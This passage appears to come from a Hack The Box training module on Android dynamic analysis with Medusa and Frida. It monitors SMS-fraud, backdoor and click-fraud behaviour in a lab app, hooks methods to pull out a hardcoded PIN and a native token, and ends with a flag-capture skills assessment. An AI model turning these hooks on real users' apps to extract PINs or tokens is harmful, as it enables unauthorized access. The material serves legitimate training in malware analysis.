[+] AccessibilityEvent, getEventType called: 8192
[+] AccessibilityEvent, getEventType called: 8192
```

#### SMS Fraud

Malicious apps employing SMS fraud techniques often send deceptive messages to trick recipients into revealing personal information, subscribing to premium services without consent, or downloading malware. Medusa's `sms_fraud/sms_fraud` module addresses this threat by monitoring and logging SMS-related activity within Android applications. It hooks into various `SmsManager` and `SmsMessage` methods to detect and record the creation of messages from protocol data units (PDUs). It also monitors the transmission of both text and multimedia messages.

```shell
(emulator-5554) medusa➤use sms_fraud/sms_fraud 
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp

<SNIP>
[+] Send multimedia message called
Destination address: 1900PREMIUM
Source address: null
Text message:

URGENT: Your account is at risk!
Click the link to secure your account now:
http://bit.ly/securityAlert
```

The module captures the messages sent automatically by the fraudulent application. If you encounter an error related to the `sendMultimediaMessage()` method having more than one overload, replace the `smsManager.sendMultimediaMessage.implementation` function with the following snippet.

```js
// For overload without 'long' parameter
smsManager.sendMultimediaMessage.overload('android.content.Context', 'android.net.Uri', 'java.lang.String', 'android.os.Bundle', 'android.app.PendingIntent').implementation = function(context, uri, locationUrl, configOverrides, pendingIntent) {
    console.log('[+] Send multimedia message called');
    console.log('Uri from which the message pdu will be read: ' + uri);
    console.log('Location url where message should be sent to: ' + locationUrl);
    return this.sendMultimediaMessage(context, uri, locationUrl, configOverrides, pendingIntent);
};

// For overload with 'long' parameter
smsManager.sendMultimediaMessage.overload('android.content.Context', 'android.net.Uri', 'java.lang.String', 'android.os.Bundle', 'android.app.PendingIntent', 'long').implementation = function(context, uri, locationUrl, configOverrides, pendingIntent, messageId) {
    console.log('[+] Send multimedia message called, Message Id: ' + messageId);
    console.log('Uri from which the message pdu will be read: ' + uri);
    console.log('Location url where message should be sent to: ' + locationUrl);
    return this.sendMultimediaMessage(context, uri, locationUrl, configOverrides, pendingIntent, messageId);
};
```

Overloading is the practice of defining multiple methods within the same class that have the same name but different parameters. This allows the same method name to perform different functions based on the arguments passed to it. While using Frida, specifying the correct overload is necessary because it allows the script to hook into the correct variant of a method with different parameters.

#### Backdoor Calls

The module `backdoor/backdoor_calls` monitors API calls frequently abused by backdoor malware. Specifically, it hooks into various overloads of the `exec` method from the `java.lang.Runtime` class to log every execution command. By intercepting these calls, the module logs information about command executions.

```shell
(emulator-5554) medusa➤use backdoor/backdoor_calls
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp

<SNIP>
--------------Backdoor monitor by @Ch0pin-----------
[*] exec() called X= pm,list,packages,-s
[*] exec() called X= ps
[*] exec() called!: netstat
[*] exec() called!: logcat -d
[*] exec() called Y= null
<SNIP>
```

Once the app starts, the module captures any commands executed immediately, monitoring for potentially malicious activities.

#### Click Toll Fraud

Designed to detect automated click activity linked to click fraud, `clickers/click_toll_fraud` hooks into several API calls that simulate user interactions, such as handling motion events, performing clicks, and injecting JavaScript into WebViews. By intercepting these functions, it logs all attempts to programmatically manipulate the user interface, a behavior commonly observed in apps that commit ad fraud or alter app functionalities without user consent.

```shell
(emulator-5554) medusa➤use clickers/click_toll_fraud
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 26551
(in-session) type ? for options:➤
----Loading toll fraud Hooks by @ch0pin-----
----Loading click_fraud Hooks by @ch0pin-----

<SNIP>
Webview client: com.hackthebox.myapp.TollSim$1
[i] Loading URL:http://clickads.profitgenerator.xyz
[i] Loading URL:javascript:(function() { document.querySelector('ads_selector').click(); })()
MotionEvent called without paremeters
[+] Dispatch touch event called on com.google.android.material.button.MaterialButton{d0bd77f VFED..C.. ........ 291,11-503,143 #102001a android:id/button2}
MotionEvent called without paremeters
[+] Dispatch touch event called on com.google.android.material.button.MaterialButton{d0bd77f VFED..C.. ...p.... 291,11-503,143 #102001a android:id/button2}
MotionEvent called without paremeters
[+] Dispatch touch event called on com.google.android.material.button.MaterialButton{d0bd77f VFED..C.. ...P..ID 291,11-503,143 #102001a android:id/button2}
[+] Perform Click detected on:com.google.android.material.button.MaterialButton
```

The module's output reveals click fraud activities, capturing automatic ad URL loads and simulated click interactions on UI elements (likely to inflate interaction metrics for profit).

#### Dynamic Code Loading

The next module we will showcase is `code_loading/native_libs`, which monitors and logs the loading of native libraries within an application. It achieves this by hooking into several methods within the `java.lang.System` class, such as `System.load`, `System.loadLibrary`, and `System.mapLibraryName`. When these methods are called, the names and paths of the loaded libraries are logged. 

Additionally, the module attaches an interceptor to `android_dlopen_ext` (a lower-level library loading function) to log any dynamically loaded libraries, especially those from user-specific paths. 

```shell
(emulator-5554) medusa➤use code_loading/native_libs 
(emulator-5554) medusa➤compile -t 5000
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 31788
(in-session) type ? for options:➤
--------Native load hook module by @ch0pin--------------

[+] The application is loading the following library: app_updates.so/updates.so
[2024-09-10 17:30:07,594 - INFO] -  Session is detached due to:process-terminated
```

After selecting the module (via the `use` command), compile the script using the `-t 5000` flag to add some delay (5000 milliseconds) before the interceptor is attached. This delay is necessary, as it allows sufficient time for the app to fully initialize and load it's required libraries. Otherwise, we may experience errors (such as `UnsatisfiedLinkError`) when trying to attach to libraries that have not yet been loaded. 

When the starts and the module is attached, the output tells us that the `app_updates.so/updates.so` library was loaded.

---
## Hooking Methods

So far, we've utilized Medusa's modules to intercept Android API calls related to certain functionalities such as SMS fraud, logging database queries, and bypassing SSL pinning. In the upcoming examples, we'll use the `hook` module to intercept methods specific to the app itself. 

#### Listing Methods

This example demonstrates listing the methods of a given class, along with its arguments and the return values. To add this hook to the `scratchpad`, we type the following.

```shell
(emulator-5554) medusa➤hook -a com.hackthebox.myapp.MainActivity

Hooks have been added to the scratchpad run 'compile' to include it in your final script
```

Next, we'll use the `compile` command to prepare the script, then `run` the app.

```shell
(emulator-5554) medusa➤ compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 6799
(in-session) type ? for options:➤
 [?] Hooking methods of com.hackthebox.myapp.MainActivity

Hooks 29, (method name, number of overloads) => $init (0) access$102 (1) access$200 (2) access$300 (3) access$400 (4) checkPin (5) convertStreamToString (6) copyTextToClipboard (7) createTrustManager (8) generateNoteIdentifier (9) isAccessibilityServiceEnabled (10) lambda$promptPin$3 (11) noteExists (12) promptForAccessibilityService (13) promptPin (14) saveNoteExamples (15) saveNoteToFile (16) sendNoteToServer (17) getPin (18) l99v11 (19) lambda$onCreate$0$com-hackthebox-myapp-MainActivity (20) lambda$onCreate$1$com-hackthebox-myapp-MainActivity (21) lambda$promptPin$2$com-hackthebox-myapp-MainActivity (22) lambda$sendNoteToServer$4$com-hackthebox-myapp-MainActivity (23) onCreate (24) onRequestPermissionsResult (25) onStart (26) onStop (27) s63c28 (28) 

<SNIP>
[ ▶︎▶︎▶︎] Entering: com.hackthebox.myapp.MainActivity.onCreate
|	\_arg[0]: null

[ ▶︎▶︎▶︎] Entering: com.hackthebox.myapp.MainActivity.promptForAccessibilityService

[ ▶︎▶︎▶︎] Entering: com.hackthebox.myapp.MainActivity.isAccessibilityServiceEnabled
|	\_arg[0]: com.hackthebox.myapp.MainActivity@1faa657
|	\_arg[1]: class com.hackthebox.myapp.CheckAppStateService
[ ◀︎◀︎◀︎ ] Exiting com.hackthebox.myapp.MainActivity.isAccessibilityServiceEnabled
	\_Returns: false

[ ◀︎◀︎◀︎ ] Exiting com.hackthebox.myapp.MainActivity.promptForAccessibilityService
	\_Returns: undefined

<SNIP>
[ ▶︎▶︎▶︎] Entering: com.hackthebox.myapp.MainActivity.promptPin
[ ◀︎◀︎◀︎ ] Exiting com.hackthebox.myapp.MainActivity.promptPin
	\_Returns: undefined

[ ◀︎◀︎◀︎ ] Exiting com.hackthebox.myapp.MainActivity.access$400
	\_Returns: undefined

[ ▶︎▶︎▶︎] Entering: com.hackthebox.myapp.MainActivity.lambda$promptPin$2$com-hackthebox-myapp-MainActivity
|	\_arg[0]: android.widget.EditText{fcf3338 VFED..CL. .F...... 0,0-938,124 aid=1073741825}
|	\_arg[1]: [object Object]
|	\_arg[2]: -1

[ ▶︎▶︎▶︎] Entering: com.hackthebox.myapp.MainActivity.checkPin
|	\_arg[0]: 1234

[ ▶︎▶︎▶︎] Entering: com.hackthebox.myapp.MainActivity.getPin
[ ◀︎◀︎◀︎ ] Exiting com.hackthebox.myapp.MainActivity.getPin
	\_Returns: 74873524

[ ◀︎◀︎◀︎ ] Exiting com.hackthebox.myapp.MainActivity.checkPin
	\_Returns: undefined

[ ◀︎◀︎◀︎ ] Exiting com.hackthebox.myapp.MainActivity.lambda$promptPin$2$com-hackthebox-myapp-MainActivity
	\_Returns: undefined
```

From the output, we find that numerous methods within MainActivity were called, with the script hooking a total of 29 methods and capturing their real-time execution. As the app launches and performs actions such as prompting for accessibility services and checking PINs, each method call is logged along with its input parameters and return values. This includes methods like `onCreate`, `promptForAccessibilityService`, `isAccessibilityServiceEnabled`, and `checkPin`.

Notably, the `checkPin` method logs the user inputting the PIN `1234`, which is then compared to `74873524` (the value returned by the `getPin` method). This illustrates how the application handles PIN verification.

#### Hooking Java Methods

We can directly hook a Java method by specifying both the method's name and its class name using the `hook -f` flag. Before doing this, be sure to run the `reset` command to clear the `scratchpad` of any previous scripts.

```shell
(emulator-5554) medusa➤reset

Script has been reset

Do you want to reset the scratchpad? (Y/n) y
```

Next, we initiate the `hook` command and fill in the fields as appropriate.

```shell
(emulator-5554) medusa➤hook -f
Enter the full name of the method(s)'s class: com.hackthebox.myapp.MainActivity
Enter a method name (CTRL+C to Exit): getPin
Enable backtrace? (y/N) N
[+] Method: getPin hook added !
Enter a method name (CTRL+C to Exit): CTRL+C
Hooks have been added to the scratchpad run 'compile' to include it in your final script
(emulator-5554) medusa➤compile

Script is compiled
```

When we run `compile`, the script is added to the `scratchpad`. Subsequently, we can view or edit its contents by executing the `pad` command.

```shell
(emulator-5554) medusa➤pad

let hook_1726056732 = Java.use('com.hackthebox.myapp.MainActivity');
let overloadCount_1726056732 = hook_1726056732['getPin'].overloads.length;
colorLog("\nTracing " +'getPin' + " [" + overloadCount_1726056732 + " overload(s)]",{ c: Color.Green });

    for (let i = 0; i < overloadCount_1726056732; i++) {
        hook_1726056732['getPin'].overloads[i].implementation = function() {
            colorLog("*** entered " +'getPin',{ c: Color.Green });

            if (arguments.length) console.log();
            for (let j = 0; j < arguments.length; j++) {
                console.log("arg[" + j + "]: " + arguments[j]);
            }
            let retval = this['getPin'].apply(this, arguments);
            console.log("retval: " + retval);
            colorLog("*** exiting " + 'getPin',{ c: Color.Green });
            return retval;
        }
    }
```

Let's now start the app and attach the script to it.

```shell
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 8574
(in-session) type ? for options:➤
Tracing getPin [1 overload(s)]
```

Assuming that the `getPin` method is triggered by tapping the `NOTES` button, let's enter a random pin in the input field and tap `OK`.

![MyNoteBook app screen with PIN entry field. Options: Cancel, OK. Text: "Capture Your Thoughts, Anytime, Anywhere!" Numeric keypad displayed.](images/module-281-063.png)


From Medusa's output, we see that the return value of `getPin` was hooked successfully, revealing the pin `74873524`.

```shell
<SNIP>
*** entered getPin
retval: 74873524
*** exiting getPin
```

#### Enumerating Native Libraries

Applications that load native libraries can be examined using the `libs -j` option. This command will reveal any libraries loaded when the application starts. Prior to running it, we will use the `reset` command to remove any previously loaded modules. 

Next, we'll start the app on the device, and then run the following command:

```shell
(emulator-5554) medusa➤libs -j com.hackthebox.myapp --attach

[i] Using device with id Device(id="emulator-5554", name="Android Emulator 5554", type='usb')
[i] Attaching to process com.hackthebox.myapp [pid:8985]
PID:8985
[+] Script loaded , enumerating modules...
[+] Please wait for the enumeration to finish, do not press any key
timeout was reached
[i] Printing Application modules:
       /data/app/~~RD9GjEZCfdSQgpY7yt7o_g==/com.google.android.webview-Bz4FCJTCxgLrHwwkaPpQZg==/oat/arm64/WebViewGoogle.odex
       /data/app/~~U8zTZX0erWgA_Kv1RV6TxQ==/com.hackthebox.myapp-_LkVpAx3-h36UEROD51j9Q==/base.apk!/lib/arm64-v8a/libmyapp.so
       /data/app/~~_ZH4FpQDpuX-6NBSXRAKzA==/com.google.android.trichromelibrary_567263634-k57akSy-DWzZmpAdxDEEXg==/TrichromeLibrary.apk!/lib/arm64-v8a/libmonochrome_64.so
```

The `--attach` option tells the hook to attach to the running application instead of starting a new one. We find that the library `libmyapp.so` was loaded, among others. 

Since we already know the name of the native library we want to examine further, let's see if we can `enumerate` its exported functions.

```shell
(emulator-5554) medusa➤enumerate com.hackthebox.myapp libmyapp.so --attach

[i] Using device with id Device(id="emulator-5554", name="Android Emulator 5554", type='usb')
[i] Attaching to process com.hackthebox.myapp [pid:9458]
PID:9458
[+] Script loaded , enumerating library:libmyapp.so exports...
[+] Please wait for the enumeration to finish, do not press any key
Found module: libmyapp.so
timeout was reached
[i] Printing lib's: libmyapp.so exported functions:
       Java_com_hackthebox_myapp_BankActivity_b52a18
       Java_com_hackthebox_myapp_BankActivity_h79j31
       Java_com_hackthebox_myapp_InfoProvider_h55r43
       Java_com_hackthebox_myapp_MainActivity_l00o99
       Java_com_hackthebox_myapp_MainActivity_l99v11
       Java_com_hackthebox_myapp_MainActivity_s63c28
       Java_com_hackthebox_myapp_NoteBookFileProvider_k98i88
       Java_com_hackthebox_myapp_NoteContentActivity_l09n63
       Java_com_hackthebox_myapp_NoteContentActivity_n64a32
       Java_com_hackthebox_myapp_NoteContentActivity_u25f39
       Java_com_hackthebox_myapp_NotesListActivity_b75f19
       _ZN7_JNIEnv11GetMethodIDEP7_jclassPKcS3_
       _ZN7_JNIEnv12NewStringUTFEPKc
       _ZN7_JNIEnv16CallObjectMethodEP8_jobjectP10_jmethodIDz
       _ZN7_JNIEnv17GetStringUTFCharsEP8_jstringPh
       _ZN7_JNIEnv21ReleaseStringUTFCharsEP8_jstringPKc
       _ZN7_JNIEnv9FindClassEPKc
       _ZN7_JNIEnv9NewObjectEP7_jclassP10_jmethodIDz
       _ZNKSt10bad_typeid4whatEv
       _ZNKSt11logic_error4whatEv
       _ZNKSt13bad_exception4whatEv
       _ZNKSt13runtime_error4whatEv
       _ZNKSt20bad_array_new_length4whatEv
       getToken
<SNIP>
```

After several moments, all the functions included in the library are prined to the terminal.

#### Hooking Native Methods

Once the previous steps (identifying the library and its functions) have been performed, we can proceed to hook native functions.

Let's try to hook the return value of the function `getToken`. At the prompt, be sure to input the necessary information .

```shell
(emulator-5554) medusa➤hook -n
Library name (e.g. libnative.so): libmyapp.so
[(i)mported] / [(e)xported] / [(a)ny - requires the function's offset] function: (i/e/a) e
Function name or offset (e.g. 0x1234): getToken
Number of arguments (enter 0 to disable logging): 0
Do you want to log the stack trace: (y/N) y
Do you want to dump the address pointed by the return value: (y/N) y
Read Buffer size (0-1024): 128

Hooks have been added to the scratchpad run 'compile' to include it in your final script
```

The prompts ask us to specify several things:
- The library name we want to examine (`libmyapp.so`)
- The function type (`exported`)
- The name of the function (`getToken`)
- The number of arguments (`0`)
- Log the stack trace (y)
- Dump the address the return value points to (y)
- Read Buffer Size (`128`)

Once have input the necessary info, we'll compile and launch the app using the following commands.

```shell
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -n 0

Spawned package : com.hackthebox.myapp on pid 6041
(in-session) type ? for options:➤[*][*] Waiting for libmyapp.so ...
[*][+] Found library at: 0x76cafad000
<SNIP>
```

Without having performed static or a more extensive dynamic analysis, we aren't certain which actions within the app actually trigger the native method. We may need to test mulitple functionalities before the function gets called. 

After starting the app, we'll begin by tapping the `SAVE` button to add a new note.

![Note-taking app screen with text: "Capture Your Thoughts, Anytime, Anywhere!" Input field with "testing" and a "Save" button. Notification: "Note saved successfully."](images/module-281-064.png)

Luckily, once the note is saved, the function is triggered. The following hex dump below is captured, along with the return value (`911df9adbacba74740d2edb5fc41c415`) of the function.

```shell
<SNIP>
           0  1  2  3  4  5  6  7  8  9  A  B  C  D  E  F  0123456789ABCDEF
00000000  39 31 31 64 66 39 61 64 62 61 63 62 61 37 34 37  911df9adbacba747
00000010  34 30 64 32 65 64 62 35 66 63 34 31 63 34 31 35  40d2edb5fc41c415
00000020  00 48 00 34 00 7a 00 74 68 72 65 61 64 2d 6c 6f  .H.4.z.thread-lo
00000030  63 61 6c 20 77 72 61 70 70 65 72 20 72 6f 75 74  cal wrapper rout
00000040  69 6e 65 20 66 6f 72 20 00 74 68 72 65 61 64 2d  ine for .thread-
00000050  6c 6f 63 61 6c 20 69 6e 69 74 69 61 6c 69 7a 61  local initializa
00000060  74 69 6f 6e 20 72 6f 75 74 69 6e 65 20 66 6f 72  tion routine for
00000070  20 00 73 69 7a 65 6f 66 20 28 00 6f 70 65 72 61   .sizeof (.opera
[<---] Leaving Native function:  getToken 
```


# Skills Assessment
---

This assessment puts your judgment to the test. Use the techniques and tools covered so far, and remember that choosing the `right tool` is just as important as knowing how to use it. While automation can speed things up, the wrong choice can waste time or miss key details. There are two apps you are tasked with analyzing:

1. `MyNoteBook`: A typical note-taking app. Saved notes are written to the device's internal storage, while a PIN is a required to view them. 
2. `QuizMaster`: This fast-paced, time-sensitive quiz game forces players enter answers to questions under pressure. If they fail to respond in time, the round ends with no points awarded. The app encourages quick thinking and fast response times.

Think critically, act strategically, and recover the flags.


